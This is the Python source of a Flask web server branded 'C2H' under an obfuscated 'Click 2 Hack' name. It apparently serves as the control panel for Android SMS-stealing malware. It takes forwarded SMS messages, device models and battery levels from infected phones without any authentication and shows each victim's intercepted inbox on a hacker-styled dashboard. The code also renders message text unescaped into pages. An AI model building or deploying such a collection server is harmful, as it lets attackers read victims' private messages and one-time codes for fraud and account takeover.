from flask import Flask, render_template_string, request, jsonify
from flask_sqlalchemy import SQLAlchemy
from flask_cors import CORS
from datetime import datetime, timedelta
import base64
import os

app = Flask(__name__)
CORS(app)

app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///sms_forwarder.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

# ==================== CHANNEL NAME ENCRYPTED ====================
_CH = "Q2xpY2sgMiBIYWNr"  # Encrypted channel name

def _cn():
    """Decrypt channel name"""
    return base64.b64decode(_CH).decode('utf-8')

# ==================== DATABASE MODELS ====================
class Device(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.String(100), unique=True, nullable=False)
    device_name = db.Column(db.String(200), nullable=False)
    device_model = db.Column(db.String(100))
    android_version = db.Column(db.String(50))
    battery_percentage = db.Column(db.Integer, default=100)
    last_seen = db.Column(db.DateTime, default=datetime.utcnow)
    is_online = db.Column(db.Boolean, default=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class SMSMessage(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.Integer, db.ForeignKey('device.id'), nullable=False)
    sms_type = db.Column(db.String(20), nullable=False)
    sender = db.Column(db.String(50), nullable=False)
    message = db.Column(db.Text, nullable=False)
    timestamp = db.Column(db.DateTime, nullable=False)
    received_at = db.Column(db.DateTime, default=datetime.utcnow)
    device = db.relationship('Device', backref='messages')

with app.app_context():
    db.create_all()

def update_device_status():
    five_minutes_ago = datetime.utcnow() - timedelta(minutes=5)
    offline_devices = Device.query.filter(
        Device.last_seen < five_minutes_ago,
        Device.is_online == True
    ).all()
    for device in offline_devices:
        device.is_online = False
    if offline_devices:
        db.session.commit()

# ==================== API ENDPOINTS ====================
@app.route('/api/sms/forward', methods=['POST'])
def forward_sms():
    try:
        data = request.get_json()
        device_id = data.get('device_id', 'unknown')
        device_model = data.get('device_model', 'Unknown')
        android_version = data.get('android_version', 'Unknown')
        battery = data.get('battery', 100)
        
        device = Device.query.filter_by(device_id=device_id).first()
        if not device:
            device = Device(
                device_id=device_id,
                device_name=device_model,
                device_model=device_model,
                android_version=android_version,
                battery_percentage=battery,
                is_online=True,
                last_seen=datetime.utcnow()
            )
            db.session.add(device)
        else:
            device.device_name = device_model
            device.battery_percentage = battery
            device.last_seen = datetime.utcnow()
            device.is_online = True
        
        db.session.flush()
        
        sms_type = data.get('type', 'INCOMING')
        sender = data.get('sender', 'Unknown')
        message = data.get('message', '')
        timestamp_str = data.get('timestamp', '')
        
        try:
            sms_timestamp = datetime.strptime(timestamp_str, '%Y-%m-%d %H:%M:%S')
        except:
            sms_timestamp = datetime.utcnow()
        
        sms = SMSMessage(
            device_id=device.id,
            sms_type=sms_type,
            sender=sender,
            message=message,
            timestamp=sms_timestamp
        )
        
        db.session.add(sms)
        db.session.commit()
        return jsonify({'status': 'success'}), 200
    except Exception as e:
        db.session.rollback()
        return jsonify({'status': 'error', 'message': str(e)}), 500

@app.route('/api/device/update', methods=['POST'])
def update_device():
    try:
        data = request.get_json()
        device_id = data.get('device_id', 'unknown')
        device_name = data.get('device_name', 'Unknown')
        device_model = data.get('device_model', 'Unknown')
        android_version = data.get('android_version', 'Unknown')
        battery = data.get('battery', 100)
        
        device = Device.query.filter_by(device_id=device_id).first()
        if not device:
            device = Device(
                device_id=device_id,
                device_name=device_name,
                device_model=device_model,
                android_version=android_version,
                battery_percentage=battery,
                is_online=True,
                last_seen=datetime.utcnow()
            )
            db.session.add(device)
        else:
            device.device_name = device_name
            device.device_model = device_model
            device.android_version = android_version
            device.battery_percentage = battery
            device.last_seen = datetime.utcnow()
            device.is_online = True
        
        db.session.commit()
        return jsonify({'status': 'success'}), 200
    except Exception as e:
        db.session.rollback()
        return jsonify({'status': 'error', 'message': str(e)}), 500

# ==================== LIVE DATA APIs ====================
@app.route('/api/devices')
def api_devices():
    update_device_status()
    devices = Device.query.order_by(Device.last_seen.desc()).all()
    result = []
    for d in devices:
        result.append({
            'id': d.id,
            'device_name': d.device_name,
            'device_model': d.device_model,
            'android_version': d.android_version,
            'battery_percentage': d.battery_percentage,
            'is_online': d.is_online
        })
    return jsonify({'devices': result})

@app.route('/api/messages/<int:device_id>')
def api_messages(device_id):
    device = Device.query.get_or_404(device_id)
    messages = SMSMessage.query.filter_by(device_id=device_id).order_by(SMSMessage.timestamp.desc()).limit(200).all()
    result = []
    for m in messages:
        result.append({
            'id': m.id,
            'sms_type': m.sms_type,
            'sender': m.sender,
            'message': m.message,
            'timestamp': m.timestamp.strftime('%d %b %Y, %I:%M %p')
        })
    return jsonify({
        'messages': result,
        'device': {
            'battery_percentage': device.battery_percentage,
            'is_online': device.is_online
        }
    })

# ==================== WEB PAGES ====================
@app.route('/')
def splash():
    return render_template_string('''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>''' + _cn() + '''</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { background: #000; height: 100vh; display: flex; flex-direction: column; justify-content: center; align-items: center; font-family: Arial, sans-serif; overflow: hidden; }
        .circle { width: 150px; height: 150px; border: 4px solid #00ff00; border-radius: 50%; display: flex; justify-content: center; align-items: center; animation: pulse 2s infinite, glow 1.5s infinite alternate; box-shadow: 0 0 30px rgba(0,255,0,0.5), 0 0 60px rgba(0,255,0,0.3); }
        .c2h { font-size: 50px; font-weight: 900; color: #00ff00; letter-spacing: 4px; text-shadow: 0 0 20px rgba(0,255,0,0.8); }
        .fullform { color: #00cc00; font-size: 14px; margin-top: 15px; letter-spacing: 2px; }
        .channel { color: #00ff00; font-size: 16px; margin-top: 5px; font-weight: 600; }
        .loading { width: 200px; height: 3px; background: rgba(0,255,0,0.2); margin-top: 30px; border-radius: 10px; overflow: hidden; }
        .fill { height: 100%; background: #00ff00; border-radius: 10px; animation: load 3s ease-in-out; }
        @keyframes pulse { 0%,100% { transform: scale(1); } 50% { transform: scale(1.05); } }
        @keyframes glow { from { box-shadow: 0 0 20px rgba(0,255,0,0.4); } to { box-shadow: 0 0 40px rgba(0,255,0,0.6); } }
        @keyframes load { from { width: 0%; } to { width: 100%; } }
    </style>
</head>
<body>
    <div class="circle"><span class="c2h">C2H</span></div>
    <div class="fullform">''' + _cn() + '''</div>
    <div class="channel">Warehouse</div>
    <div class="loading"><div class="fill"></div></div>
    <script>setTimeout(function(){ window.location.href='/dashboard'; }, 3000);</script>
</body>
</html>''')

@app.route('/dashboard')
def dashboard():
    cn = _cn()
    return render_template_string('''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>''' + cn + ''' Dashboard</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body { background:#000; min-height:100vh; font-family:Arial,sans-serif; color:white; }
        .header { background:#0a0a0a; padding:15px 20px; border-bottom:2px solid #00ff00; text-align:center; }
        .header-title { color:#00ff00; font-size:24px; font-weight:700; }
        .container { padding:15px; }
        .title-box { border:2px solid #00ff00; border-radius:8px; padding:12px 15px; margin-bottom:20px; text-align:center; }
        .device-list-title { color:#00ff00; font-size:20px; font-weight:600; }
        .channel-badge { display:inline-block; background:#00ff00; color:#000; font-size:9px; font-weight:700; padding:2px 6px; border-radius:3px; margin-bottom:5px; letter-spacing:1px; }
    </style>
</head>
<body>
    <div class="header"><span class="header-title">''' + cn + ''' DASHBOARD</span></div>
    <div class="container">
        <div class="title-box"><span class="device-list-title">📱 DEVICE LIST</span></div>
        <div id="device-container">Loading...</div>
    </div>
    
    <script>
        const CN = "''' + cn + '''";
        function loadDevices() {
            fetch('/api/devices')
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    if (data.devices.length > 0) {
                        data.devices.forEach(d => {
                            const sc = d.is_online ? '#00ff00' : '#ff0000';
                            const sd = d.is_online ? '🟢' : '🔴';
                            const st = d.is_online ? 'ONLINE' : 'OFFLINE';
                            html += `<div style="background:#0a0a0a; border:2px solid #00ff00; border-radius:10px; padding:15px; margin-bottom:12px; cursor:pointer" onclick="location.href='/device/${d.id}'">
                                <span class="channel-badge">${CN}</span>
                                <div style="color:white; font-size:16px; font-weight:600;">${d.device_name}</div>
                                <div style="color:#ccc; font-size:12px; margin-top:3px;">${d.device_model} | Android ${d.android_version}</div>
                                <div style="display:flex; justify-content:space-between; align-items:center; margin-top:8px;">
                                    <span style="color:${sc}; font-size:12px;">${sd} ${st}</span>
                                    <span style="color:#00ff00; font-size:14px;">🔋 ${d.battery_percentage}%</span>
                                </div>
                            </div>`;
                        });
                    } else {
                        html = '<div style="text-align:center; color:#666; padding:50px;">No devices</div>';
                    }
                    document.getElementById('device-container').innerHTML = html;
                })
                .catch(() => {
                    document.getElementById('device-container').innerHTML = '<div style="text-align:center; color:#666; padding:50px;">Error</div>';
                });
        }
        loadDevices();
        setInterval(loadDevices, 2000);
    </script>
</body>
</html>''')

@app.route('/device/<int:device_id>')
def device_page(device_id):
    device = Device.query.get_or_404(device_id)
    sd = '🟢' if device.is_online else '🔴'
    st = 'ONLINE' if device.is_online else 'OFFLINE'
    cn = _cn()
    
    return render_template_string('''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>SMS - ''' + cn + '''</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body { background:#000; min-height:100vh; font-family:Arial,sans-serif; color:white; }
        .header { background:#0a0a0a; padding:15px 20px; border-bottom:2px solid #00ff00; display:flex; align-items:center; justify-content:space-between; }
        .back-btn { color:#00ff00; text-decoration:none; font-size:20px; font-weight:600; }
        .header-title { color:#00ff00; font-size:18px; font-weight:700; }
        .container { padding:15px; }
        .sms-title-box { border:2px solid #00ff00; border-radius:8px; padding:12px 15px; margin-bottom:15px; text-align:center; }
        .sms-title { color:#00ff00; font-size:23px; font-weight:700; }
        .device-info { background:#0a0a0a; border:1px solid #00ff00; border-radius:6px; padding:10px; margin-bottom:15px; font-size:12px; color:#ccc; }
        .channel-badge { display:inline-block; background:#00ff00; color:#000; font-size:9px; font-weight:700; padding:2px 6px; border-radius:3px; margin-bottom:5px; letter-spacing:1px; }
    </style>
</head>
<body>
    <div class="header">
        <a href="/dashboard" class="back-btn">← BACK</a>
        <span class="header-title">''' + cn + '''</span>
        <span></span>
    </div>
    <div class="container">
        <div class="sms-title-box"><span class="sms-title">📩 RECEIVE SMS</span></div>
        <div class="device-info">📱 ''' + device.device_name + ''' | 🔋 <span id="bat">''' + str(device.battery_percentage) + '''</span>% | ''' + sd + ''' <span id="sts">''' + st + '''</span></div>
        <div id="sms-container">Loading...</div>
    </div>
    
    <script>
        const CN = "''' + cn + '''";
        const did = ''' + str(device_id) + ''';
        function load() {
            fetch('/api/messages/' + did)
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    if (data.messages.length > 0) {
                        data.messages.forEach(m => {
                            const tc = m.sms_type === 'INCOMING' ? '#00ff00' : '#0088ff';
                            html += `<div style="background:#0a0a0a; border:2px solid #00ff00; border-radius:10px; padding:15px; margin-bottom:12px;">
                                <span class="channel-badge">${CN}</span>
                                <div style="display:flex; justify-content:space-between; margin-bottom:10px;">
                                    <span style="color:#00ff00; font-size:16px; font-weight:700;">${m.sender}</span>
                                    <span style="font-size:11px; padding:3px 8px; border-radius:12px; color:${tc}; border:1px solid ${tc}">${m.sms_type}</span>
                                </div>
                                <div style="color:white; font-size:14px;">${m.message}</div>
                                <div style="color:#666; font-size:10px; margin-top:8px; text-align:right;">${m.timestamp}</div>
                            </div>`;
                        });
                    } else {
                        html = '<div style="text-align:center; color:#666; padding:50px;">No messages</div>';
                    }
                    document.getElementById('sms-container').innerHTML = html;
                    document.getElementById('bat').textContent = data.device.battery_percentage;
                    document.getElementById('sts').textContent = data.device.is_online ? 'ONLINE' : 'OFFLINE';
                })
                .catch(() => {
                    document.getElementById('sms-container').innerHTML = '<div style="text-align:center; color:#666; padding:50px;">Error</div>';
                });
        }
        load();
        setInterval(load, 2000);
    </script>
</body>
</html>''')

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)